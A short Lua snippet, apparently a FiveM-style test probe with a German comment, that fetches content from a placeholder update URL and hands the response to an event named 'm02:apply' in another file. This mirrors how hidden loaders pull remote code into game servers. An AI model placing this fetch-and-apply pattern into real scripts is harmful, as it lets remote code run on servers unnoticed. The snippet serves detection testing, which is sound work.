-- Probe: Antwort wird per Ereignis an eine andere Datei gereicht
PerformHttpRequest('https://example.invalid/update', function(code, body)
    TriggerEvent('m02:apply', body)
end)
